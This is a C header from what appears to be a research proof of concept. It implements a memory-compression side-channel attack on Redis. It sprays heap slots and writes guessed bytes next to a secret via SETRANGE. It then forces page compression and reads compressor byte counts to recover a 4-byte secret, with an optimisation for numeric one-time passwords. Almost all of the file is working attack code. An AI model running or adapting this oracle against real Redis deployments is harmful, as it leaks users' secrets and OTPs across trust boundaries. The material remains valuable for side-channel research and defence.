#ifndef ATTACK_REDIS_ORACLE_H
#define ATTACK_REDIS_ORACLE_H

#include <assert.h>
#include <errno.h>
#include <limits.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <sys/types.h>
#include <unistd.h>
#include <hiredis/hiredis.h>
#include "wkdm/wkdm.h"
#include "common.h"
#include "pressure.h"

/* xzone bin-192 layout. */
#define SLOTS_PER_CHUNK   73          /* 16384 / 224 bytes per slot */
#define FILLER_VALUE_LEN  192         /* SDS value length = Redis bin class */
/* Pre-spray budget for exhausting existing free slots in the 224-byte class.
 * Override via WKDM_PRE_SPRAY (default 2000 chunks' worth of slots). */
static inline int pre_spray_count(void) {
  const char *s = getenv("WKDM_PRE_SPRAY");
  return s ? atoi(s) : (2000 * SLOTS_PER_CHUNK);
}
#define PRE_SPRAY_COUNT   pre_spray_count()
static inline int post_spray_count(void) {
  const char *s = getenv("WKDM_POST_SPRAY");
  return s ? atoi(s) : (SLOTS_PER_CHUNK - 3);
}
#define POST_SPRAY_COUNT  post_spray_count()

/* Redis SDS value length and usable probe-word span. */
#define REDIS_MAX_PREFIX_W  47    /* slot words 1..47 fully attacker-controlled */

/* SETRANGE always writes this many words at value[29..188] so no stale
 * bytes from a previous call survive. Must match CAL_SEND_LEN. */
#define ATTACK_SEND_LEN     40

/* Set by redis_enter_lowpage_mode: tracks whether the attacker connection
 * is in CLIENT REPLY OFF state, so redis_send_prefix_key can skip the
 * per-call CLIENT REPLY SKIP once persistent OFF is active. */
static int g_redis_reply_off = 0;

/* Flip the attacker connection into a low-dirty-page mode. Send CLIENT
 * NO-TOUCH ON (suppresses LRU/LFU update on lookupKey* for reads and
 * writes in Redis >= 7.2) then CLIENT REPLY OFF (server suppresses all
 * replies until ON; saves the reply-buffer page dirty and lets us stop
 * sending CLIENT REPLY SKIP per hot-path iteration).
 *
 * Must be called AFTER any setup commands that require replies (AUTH,
 * PING pre-warm, explicit SETs that check return). After this, the
 * connection is fire-and-forget; do not issue redisCommand() on it. */
static inline int redis_enter_lowpage_mode(redisContext *rc) {
  redisReply *r = redisCommand(rc, "CLIENT NO-TOUCH ON");
  if (!r) return -1;
  int ok = (r->type == REDIS_REPLY_STATUS);
  freeReplyObject(r);
  if (!ok) return -1;

  if (redisAppendCommand(rc, "CLIENT REPLY OFF") != REDIS_OK) return -1;
  int done = 0;
  while (!done) {
    if (redisBufferWrite(rc, &done) != REDIS_OK) return -1;
  }
  g_redis_reply_off = 1;
  return 0;
}

/* Send prefix words to the given key, fire-and-forget.
 *
 * SETRANGE is the most compact wire encoding for writing 4N raw bytes
 * at a fixed offset; EVALSHA/FCALL/BITFIELD all lose on either wire size
 * or extra bookkeeping. Before redis_enter_lowpage_mode has been called
 * we prepend CLIENT REPLY SKIP per-call to suppress the reply without
 * a round-trip; after that, REPLY OFF is persistent and the SKIP is
 * unnecessary so we drop it. */
static inline int redis_send_prefix_key(redisContext *rc, const char *key,
                                        const uint32_t *words, uint16_t nwords) {
  if (nwords > REDIS_MAX_PREFIX_W) return -1;

  if (!g_redis_reply_off) {
    if (redisAppendCommand(rc, "CLIENT REPLY SKIP") != REDIS_OK) return -1;
  }

  uint16_t offset = (uint16_t)(189 - 4 * nwords);
  char offstr[16];
  int olen = snprintf(offstr, sizeof offstr, "%u", (unsigned)offset);

  const char *argv[4] = {"SETRANGE", key, offstr, (const char *)words};
  size_t argvlen[4] = {8, strlen(key), (size_t)olen, (size_t)nwords * sizeof(uint32_t)};

  if (redisAppendCommandArgv(rc, 4, argv, argvlen) != REDIS_OK) return -1;

  int done = 0;
  while (!done) {
    if (redisBufferWrite(rc, &done) != REDIS_OK) return -1;
  }
  return 0;
}
#include "solver.h"


/* Stage 1 multi-slot: 16 candidates per group test. */
#define ATTACK_MULTI_K 16

#define ATTACK_PRESSURE_MARGIN_MB 25
#define ATTACK_CHURN_WORKERS 2
#define ATTACK_ATTACKER_CORE_TAG 1
#define ATTACK_CHURN_CORE_TAG_BASE 2
/* Fraction of each worker region kept resident before cycling pages out. */
#define ATTACK_CHURN_WINDOW_PCT 93
/* Incompressible cold allocation (MB), compressed before measuring starts. */
#define ATTACK_COLD_ALLOC_MB 768

/* Vote lead required for classify_prefix decision. Margin 3 = need 4
 * match votes with 4-vote lead over nomatch; robust to single-sample noise. */
#define ATTACK_CLASSIFY_MARGIN 3

/* classify_prefix return values */
#define CLASSIFY_UNKNOWN (-1)
#define CLASSIFY_NOMATCH 0
#define CLASSIFY_MATCH 1

#define ATTACK_STAGE1_PROBE_LOW_BITS 0x1u
/* Per-classification retry cap. 40 gives margin=3 enough samples. */
#define ATTACK_DEFAULT_RETRIES 40

/* Keep only single-probe-chunk compression events. Probe chunk
 * compresses to 300-700 B; zero pages ~64 B (< FLOOR); multi-page
 * batches ~7800+ B (> MAX). Both env-overridable. */
static inline int attack_delta_floor(void) {
  const char *s = getenv("WKDM_DELTA_FLOOR");
  return s ? atoi(s) : 100;
}
static inline int attack_delta_max(void) {
  const char *s = getenv("WKDM_DELTA_MAX");
  return s ? atoi(s) : 1024;
}
#define ATTACK_DELTA_FLOOR  attack_delta_floor()
#define ATTACK_DELTA_MAX    attack_delta_max()

static inline int attack_delta_tol(void) {
  return env_get_int("WKDM_DELTA_TOL", 28, 0, 64);
}

#define ATTACK_CHARSET_MAX 256

typedef struct {
  redisContext *rc;                    /* redis connection for SETRANGE delivery */
  const char *probe_key;               /* SDS key name for probe (for SETRANGE) */
  int numeric_otp;                     /* if 1: secret is 4 ASCII digits; constrain Stage 1+2 */
  uint8_t charset[ATTACK_CHARSET_MAX]; /* optional 4-byte secret alphabet, in search order */
  int charset_len;
  pressure_t *pressure;                /* churn workers, paused during decomp polls */
} attack_ctx_t;

/* Numeric-OTP optimization helpers. The 4-byte secret has each byte in
 * {'0'..'9'} = 0x30..0x39 (10000 possible values).
 *
 * upper22 = (b1>>2) | (b2<<6) | (b3<<14)   (bits 10..31 of secret)
 * group   = upper22 >> 4 = (b3<<10) | (b2<<2)  (since b1 top 2 bits are 0
 *           for ASCII digits, b1>>2 contributes only to upper22 bits 0..3)
 * lower9  = b0 | ((b1 & 1) << 8)             (bits 0..8 of secret) */
static inline int numeric_otp_groups(uint32_t *out, int max_n) {
  int n = 0;
  for (uint32_t b3 = 0x30; b3 <= 0x39; b3++) {
    for (uint32_t b2 = 0x30; b2 <= 0x39; b2++) {
      if (n < max_n) out[n++] = (b3 << 10) | (b2 << 2);
    }
  }
  return n;  /* 100 */
}
static inline int numeric_otp_lower9s(uint32_t *out, int max_n) {
  int n = 0;
  for (uint32_t b1_bit0 = 0; b1_bit0 < 2; b1_bit0++) {
    for (uint32_t b0 = 0x30; b0 <= 0x39; b0++) {
      if (n < max_n) out[n++] = b0 | (b1_bit0 << 8);
    }
  }
  return n;  /* 20 */
}

typedef struct {
  int candidates_tested;
  double calibration_s;   /* time in find_filler */
  double elapsed_s;       /* search time only, excludes calibration */
} attack_stats_t;

typedef struct {
  packet_counts_t counts;  /* filler composition; total_packets(&counts) = length in words */
  int hi;                  /* bit count at which chunks_hi crossed chunks_floor */
  int match_delta;
  int nomatch_delta;       /* match_delta == nomatch_delta - 64 by construction */
  int bucket;              /* filler bucket that produced this calibration; Stage 1/2
                              must rebuild fillers with this bucket so the scan matches
                              the anchors. OTP mode may rotate off the default bucket 7
                              in find_filler(); without this field the scan would use
                              the wrong bucket. */
} calibration_t;

typedef struct {
  int found;
  uint32_t recovered_upper;
  int recovered_bit9;
  attack_stats_t stats;
} stage1_result_t;

typedef struct {
  int found;
  uint32_t recovered_word;
  attack_stats_t stats;
  calibration_t calibration;
} stage2_result_t;

/* Build the fixed-width SETRANGE body used by both calibration and
 * classification: [zero pad | filler | payload]. Keeping the non-zero
 * words right-aligned preserves the same 4-packet group boundaries in
 * both phases. */
static inline void build_oracle_send_buf(uint32_t *send_buf,
                                         const uint32_t *filler, int filler_words,
                                         const uint32_t *payload, int payload_words) {
  int prefix_len = filler_words + payload_words;
  assert(prefix_len <= ATTACK_SEND_LEN);

  memset(send_buf, 0, ATTACK_SEND_LEN * sizeof(uint32_t));
  int pad = ATTACK_SEND_LEN - prefix_len;
  if (filler_words > 0) {
    memcpy(send_buf + pad, filler, (size_t)filler_words * sizeof(uint32_t));
  }
  if (payload_words > 0) {
    memcpy(send_buf + pad + filler_words, payload,
           (size_t)payload_words * sizeof(uint32_t));
  }
  ((uint8_t *)send_buf)[0] = 0;
}

/* =========================================================================
 * Decompression oracle
 * =========================================================================
 * After each write, sleep WKDM_DECOMP_WAIT_MS for churn to compress the probe page, pause churn,
 * fault the page back in with STRLEN on the probe key, and read the
 * vm.compressor_bytes_used drop. TYPE + STRLEN on a warm key pre-fault everything
 * except o->ptr, so the drop is the probe page's compressed size. */

#define DECOMP_DROP_POLL_NS  (10000000ULL)  /* 10 ms */
#define DECOMP_SETTLE_NS     (500000L)      /* 500 us quiet period after the last decrease */
#define DECOMP_DRAIN_NS      (2000000L)     /* 2 ms */
#define DECOMP_MAX_STEPS     3              /* more decreases per poll means a background fault burst */
#define DECOMP_STABLE_NS     (500000ULL)    /* counter must hold this long before the snapshot */
#define DECOMP_STABLE_MAX_NS (5000000ULL)   /* cap on the stability wait */
#define DECOMP_WARM_KEY      "k:warm"   /* existing short string, created before low-page mode */

/* Fire-and-forget single-key command (TYPE: dict + robj, STRLEN: also o->ptr). */
static inline int redis_append_touch(redisContext *rc, const char *cmd, const char *key) {
  if (!g_redis_reply_off && redisAppendCommand(rc, "CLIENT REPLY SKIP") != REDIS_OK) return -1;
  return redisAppendCommand(rc, "%s %s", cmd, key) == REDIS_OK ? 0 : -1;
}

static inline int redis_flush(redisContext *rc) {
  int done = 0;
  while (!done) {
    if (redisBufferWrite(rc, &done) != REDIS_OK) return -1;
  }
  return 0;
}

/* Trigger a probe read and return the last bytes_used decrease (the probe page fault). */
static inline int64_t poll_decomp_cumul(const attack_ctx_t *ctx) {
  pressure_t *p = ctx->pressure;
  pause_workers(p);
  /* Pre-warm dictEntry, robj and the STRLEN path so only the probe SDS page faults in below. */
  if (redis_append_touch(ctx->rc, "TYPE", ctx->probe_key) < 0 ||
      redis_append_touch(ctx->rc, "STRLEN", DECOMP_WARM_KEY) < 0 || redis_flush(ctx->rc) < 0) {
    resume_workers(p);
    return INT64_MIN;
  }
  /* Format the trigger before the snapshot so no attacker heap page faults in the window. */
  if (redis_append_touch(ctx->rc, "STRLEN", ctx->probe_key) < 0) {
    resume_workers(p);
    return INT64_MIN;
  }
  { struct timespec d = {0, DECOMP_DRAIN_NS}; nanosleep(&d, NULL); }

  /* Wait for in-flight compressions and pre-warm faults to finish. */
  uint64_t bused_before = get_compressor_bytes_used();
  {
    uint64_t t0 = now_ns(), t_change = t0;
    while (now_ns() - t_change < DECOMP_STABLE_NS && now_ns() - t0 < DECOMP_STABLE_MAX_NS) {
      uint64_t v = get_compressor_bytes_used();
      if (v != bused_before) { bused_before = v; t_change = now_ns(); }
    }
  }
  if (redis_flush(ctx->rc) < 0) {
    resume_workers(p);
    return INT64_MIN;
  }

  /* Track each counter step; the probe value is read last, so its fault is the last decrease. */
  uint64_t prev = bused_before;
  int64_t last_step = 0;
  int n_steps = 0;
  uint64_t t_last = 0;
  uint64_t drop_end = now_ns() + DECOMP_DROP_POLL_NS;
  for (;;) {
    uint64_t t = now_ns();
    if (t >= drop_end) break;
    if (t_last && t - t_last >= (uint64_t)DECOMP_SETTLE_NS) break;
    uint64_t v = get_compressor_bytes_used();
    if (v == prev) continue;
    if (v < prev) {
      last_step = (int64_t)(prev - v);
      n_steps++;
      t_last = t;
    }
    prev = v;
  }

  resume_workers(p);
  if (getenv("WKDM_VERBOSE"))
    fprintf(stderr, "[verbose] decomp steps=%d cumul=%lld\n", n_steps,
            (long long)(int64_t)(bused_before - prev));
  return n_steps > DECOMP_MAX_STEPS ? 0 : last_step;
}

/* Send a prefix, wait for compression, and return the decompression drop. */
static inline int64_t send_and_measure(const attack_ctx_t *ctx, const uint32_t *prefix,
                                       int prefix_len) {
  int wait_ms = env_get_int("WKDM_DECOMP_WAIT_MS", 120, 1, 5000);
  if (redis_send_prefix_key(ctx->rc, ctx->probe_key, prefix, (uint16_t)prefix_len) < 0) return 0;
  usleep((useconds_t)wait_ms * 1000u);
  int64_t d = poll_decomp_cumul(ctx);
  if (getenv("WKDM_VERBOSE")) fprintf(stderr, "[verbose] decomp drop=%lld\n", (long long)d);
  return d == INT64_MIN ? 0 : d;
}

static inline int classify_delta_vote(int64_t d, int match_delta, int nomatch_delta, int tol) {
  int64_t match_dist = llabs(d - (int64_t)match_delta);
  int64_t nomatch_dist = llabs(d - (int64_t)nomatch_delta);

  if (d >= (int64_t)match_delta - tol && d <= (int64_t)match_delta + tol &&
      match_dist <= nomatch_dist) {
    return CLASSIFY_MATCH;
  }
  if (d >= (int64_t)nomatch_delta - tol && d <= (int64_t)nomatch_delta + tol &&
      nomatch_dist < match_dist) {
    return CLASSIFY_NOMATCH;
  }
  return CLASSIFY_UNKNOWN;
}

/* Return the number of bounded-nearest match votes observed over retries. */
static inline int classify_prefix_count(const attack_ctx_t* ctx, const uint32_t* filler,
                                        int filler_words, const uint32_t* payload, int payload_words,
                                        int retries, int match_delta, int nomatch_delta) {
  uint32_t send_buf[ATTACK_SEND_LEN];
  build_oracle_send_buf(send_buf, filler, filler_words, payload, payload_words);

  int match_votes = 0;
  int tol = attack_delta_tol();
  int floor = ATTACK_DELTA_FLOOR;
  int ceil = ATTACK_DELTA_MAX;
  int valid = 0;
  int max_attempts = retries * 4;
  for (int r = 0; r < max_attempts && valid < retries; r++) {
    int64_t d = send_and_measure(ctx, send_buf, ATTACK_SEND_LEN);
    if (d <= 0 || d < floor || d > ceil) continue;  /* dirty/multi-batch */
    valid++;
    if (classify_delta_vote(d, match_delta, nomatch_delta, tol) == CLASSIFY_MATCH) {
      match_votes++;
    }
  }
  return match_votes;
}

/* Vote-based classification: assign a vote to the nearest anchor only if
 * the sample falls within a bounded tolerance band around that anchor;
 * other samples abstain as noise. Early-exit when vote lead >=
 * decision_margin + 1. */
static inline int classify_prefix(const attack_ctx_t* ctx, const uint32_t* filler,
                                  int filler_words, const uint32_t* payload, int payload_words,
                                  int retries, int match_delta, int nomatch_delta,
                                  int decision_margin) {
  /* Full-width SETRANGE; use the same right-aligned layout as calibration
   * so packet grouping and command overhead stay identical. */
  uint32_t send_buf[ATTACK_SEND_LEN];
  build_oracle_send_buf(send_buf, filler, filler_words, payload, payload_words);

  int match_votes = 0, nomatch_votes = 0;
  int required_lead = decision_margin + (decision_margin == 0);
  int tol = attack_delta_tol();
  int result = CLASSIFY_UNKNOWN;
  int log_deltas = env_get_int("WKDM_LOG_CLASSIFY_DELTAS", 0, 0, 1);
  int log_limit = env_get_int("WKDM_LOG_CLASSIFY_DELTAS_MAX", 16, 1, 64);
  int log_always = env_get_int("WKDM_LOG_CLASSIFY_DELTAS_ALL", 0, 0, 1);
  static int logged_delta_samples = 0;
  int collect_deltas = log_deltas && (log_always || !logged_delta_samples);
  int64_t delta_samples[64];
  int delta_count = 0;
  int floor = ATTACK_DELTA_FLOOR;
  int ceil = ATTACK_DELTA_MAX;
  int valid = 0;
  int max_attempts = retries * 4;
  for (int r = 0; r < max_attempts && valid < retries; r++) {
    int64_t d = send_and_measure(ctx, send_buf, ATTACK_SEND_LEN);
    if (d <= 0 || d < floor || d > ceil) continue;  /* dirty/multi-batch event */
    valid++;
    if (collect_deltas && delta_count < log_limit) delta_samples[delta_count++] = d;

    int vote = classify_delta_vote(d, match_delta, nomatch_delta, tol);
    if (vote == CLASSIFY_MATCH) match_votes++;
    else if (vote == CLASSIFY_NOMATCH) nomatch_votes++;
    if (match_votes >= nomatch_votes + required_lead ||
        nomatch_votes >= match_votes + required_lead) break;
  }
  if (match_votes > nomatch_votes) {
    result = CLASSIFY_MATCH;
  } else if (nomatch_votes > match_votes) {
    result = CLASSIFY_NOMATCH;
  }

  if (collect_deltas) {
    char sample_buf[512];
    int off = 0;
    for (int i = 0; i < delta_count && off < (int)sizeof(sample_buf); i++) {
      off += snprintf(sample_buf + off, sizeof(sample_buf) - (size_t)off,
                      "%s%lld", i == 0 ? "" : ",", (long long)delta_samples[i]);
      if (off >= (int)sizeof(sample_buf)) break;
    }
    sample_buf[sizeof(sample_buf) - 1] = '\0';
    LOG_INFO("classify_prefix delta samples: retries=%d tol=%d match=%d nomatch=%d samples=[%s] votes=%d/%d result=%d\n",
             retries, tol, match_delta, nomatch_delta, sample_buf,
             match_votes, nomatch_votes, result);
    logged_delta_samples = 1;
  }

  return result;
}

/* Stages */
int stage1_calibration_probe(const attack_ctx_t* ctx, calibration_t* cal_out);
int run_stage1(const attack_ctx_t* ctx, int retries, int decision_margin, uint32_t scan_lo_upper22,
               uint32_t scan_hi_upper22, const calibration_t* cal_in, stage1_result_t* result);
int run_stage2(const attack_ctx_t* ctx, int retries, int decision_margin, uint32_t recovered_upper,
               int recovered_bit9, stage2_result_t* result);

#endif /* ATTACK_REDIS_ORACLE_H */
